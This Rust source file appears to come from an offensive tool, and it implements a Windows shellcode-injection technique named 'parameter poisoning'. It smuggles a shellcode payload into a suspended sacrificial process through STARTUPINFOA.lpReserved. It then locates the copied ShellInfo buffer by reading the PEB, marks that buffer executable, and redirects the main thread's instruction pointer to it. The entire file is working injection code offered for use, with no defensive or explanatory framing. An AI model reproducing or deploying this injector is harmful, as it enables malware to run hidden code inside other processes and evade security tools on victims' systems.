#![cfg(all(windows, target_arch = "x86_64"))]
#![allow(non_snake_case)]

use std::ptr::null_mut;

use ntapi::ntmmapi::{NtProtectVirtualMemory, NtReadVirtualMemory};
use ntapi::ntpsapi::{
    NtQueryInformationProcess, ProcessBasicInformation, PROCESS_BASIC_INFORMATION,
};
use winapi::ctypes::c_void;
use winapi::shared::ntdef::NT_SUCCESS;
use winapi::um::errhandlingapi::GetLastError;
use winapi::um::handleapi::CloseHandle;
use winapi::um::processthreadsapi::{
    CreateProcessA, GetThreadContext, ResumeThread, SetThreadContext, TerminateProcess,
    PROCESS_INFORMATION, STARTUPINFOA,
};
use winapi::um::winbase::{CREATE_SUSPENDED, CREATE_UNICODE_ENVIRONMENT};
use winapi::um::winnt::{CONTEXT, PAGE_EXECUTE_READ};

use crate::logger::{log_debug, log_info, log_ok, log_step, log_warn};

const CONTEXT_CONTROL_FLAG: u32 = 0x00100001;
const PEB_PROCESS_PARAMETERS_OFFSET: usize = 0x20;
const RTL_USER_PROCESS_PARAMETERS_SHELL_INFO_OFFSET: usize = 0xD0;
const PEB_READ_SIZE: usize = 0x1000;
const PARAMS_READ_SIZE: usize = 0x400;

#[repr(C, align(16))]
struct AlignedContext {
    ctx: CONTEXT,
}

fn terminate_and_close(pi: &PROCESS_INFORMATION) {
    unsafe {
        let _ = TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
}

pub fn run_parameter_poisoning(target: &str, payload_path: &str) -> Result<(), String> {
    log_step(1, "Reading shellcode payload");
    let payload = std::fs::read(payload_path)
        .map_err(|e| format!("Failed to read payload '{}': {}", payload_path, e))?;
    if payload.is_empty() {
        return Err("Payload is empty".to_string());
    }
    if payload.contains(&0) {
        log_warn("Payload contains null bytes; ShellInfo copy stops at the first one");
    }
    log_debug(&format!("Shellcode size: {} bytes", payload.len()));

    let mut payload_ansi: Vec<u8> = payload.clone();
    payload_ansi.push(0);

    let target_ansi: Vec<u8> = target.bytes().chain(Some(0)).collect();

    unsafe {
        log_step(2, "Creating sacrificial process with poisoned lpReserved");
        let mut si: STARTUPINFOA = std::mem::zeroed();
        si.cb = std::mem::size_of::<STARTUPINFOA>() as u32;
        si.lpReserved = payload_ansi.as_ptr() as *mut i8;

        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        let ok = CreateProcessA(
            target_ansi.as_ptr() as *const i8,
            null_mut(),
            null_mut(),
            null_mut(),
            0,
            CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT,
            null_mut(),
            null_mut(),
            &mut si,
            &mut pi,
        );

        if ok == 0 {
            return Err(format!("CreateProcessA failed: {}", GetLastError()));
        }

        log_ok(&format!("Process created. PID: {}", pi.dwProcessId));

        let mut pbi: PROCESS_BASIC_INFORMATION = std::mem::zeroed();
        let status = NtQueryInformationProcess(
            pi.hProcess as *mut c_void,
            ProcessBasicInformation,
            &mut pbi as *mut _ as *mut c_void,
            std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            terminate_and_close(&pi);
            return Err(format!("NtQueryInformationProcess failed: {:#X}", status));
        }

        log_debug(&format!("PEB address: {:?}", pbi.PebBaseAddress));

        log_step(3, "Reading PEB and ProcessParameters");
        let mut peb_buf: [u8; PEB_READ_SIZE] = [0; PEB_READ_SIZE];
        let mut bytes_read = 0usize;

        let status = NtReadVirtualMemory(
            pi.hProcess as *mut c_void,
            pbi.PebBaseAddress as *mut c_void,
            peb_buf.as_mut_ptr() as *mut c_void,
            peb_buf.len(),
            &mut bytes_read,
        );

        if !NT_SUCCESS(status) {
            terminate_and_close(&pi);
            return Err(format!("NtReadVirtualMemory(PEB) failed: {:#X}", status));
        }

        let params_ptr =
            *(peb_buf.as_ptr().add(PEB_PROCESS_PARAMETERS_OFFSET) as *const usize);

        if params_ptr == 0 {
            terminate_and_close(&pi);
            return Err("ProcessParameters is null".to_string());
        }

        log_debug(&format!("RTL_USER_PROCESS_PARAMETERS: {:#X}", params_ptr));

        let mut params_buf: [u8; PARAMS_READ_SIZE] = [0; PARAMS_READ_SIZE];
        let status = NtReadVirtualMemory(
            pi.hProcess as *mut c_void,
            params_ptr as *mut c_void,
            params_buf.as_mut_ptr() as *mut c_void,
            params_buf.len(),
            &mut bytes_read,
        );

        if !NT_SUCCESS(status) {
            terminate_and_close(&pi);
            return Err(format!("NtReadVirtualMemory(params) failed: {:#X}", status));
        }

        let shell_info_buffer =
            *(params_buf.as_ptr().add(RTL_USER_PROCESS_PARAMETERS_SHELL_INFO_OFFSET)
                as *const usize);

        if shell_info_buffer == 0 {
            terminate_and_close(&pi);
            return Err(
                "ShellInfo.Buffer is null; lpReserved may not have been copied".to_string(),
            );
        }

        log_ok(&format!("ShellInfo.Buffer: {:#X}", shell_info_buffer));

        log_step(4, "Setting ShellInfo memory to executable");
        let mut old_protect: u32 = 0;
        let mut region_size = payload_ansi.len();
        let mut region_base = shell_info_buffer as *mut c_void;

        let status = NtProtectVirtualMemory(
            pi.hProcess as *mut c_void,
            &mut region_base as *mut *mut c_void,
            &mut region_size,
            PAGE_EXECUTE_READ,
            &mut old_protect,
        );

        if !NT_SUCCESS(status) {
            terminate_and_close(&pi);
            return Err(format!("NtProtectVirtualMemory failed: {:#X}", status));
        }

        log_ok("Memory protection changed to RX");

        log_step(5, "Hijacking main thread via SetThreadContext");
        let mut aligned_ctx: AlignedContext = std::mem::zeroed();
        aligned_ctx.ctx.ContextFlags = CONTEXT_CONTROL_FLAG;

        if GetThreadContext(pi.hThread, &mut aligned_ctx.ctx) == 0 {
            terminate_and_close(&pi);
            return Err(format!("GetThreadContext failed: {}", GetLastError()));
        }

        log_info(&format!("Original RIP: {:#X}", aligned_ctx.ctx.Rip));
        aligned_ctx.ctx.Rip = shell_info_buffer as u64;
        log_info(&format!("New RIP: {:#X}", aligned_ctx.ctx.Rip));

        if SetThreadContext(pi.hThread, &aligned_ctx.ctx) == 0 {
            terminate_and_close(&pi);
            return Err(format!("SetThreadContext failed: {}", GetLastError()));
        }

        log_ok("Thread context updated");

        log_step(6, "Resuming thread");
        ResumeThread(pi.hThread);

        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);

        log_ok("Parameter poisoning complete; shellcode is running in the sacrificial process");
        Ok(())
    }
}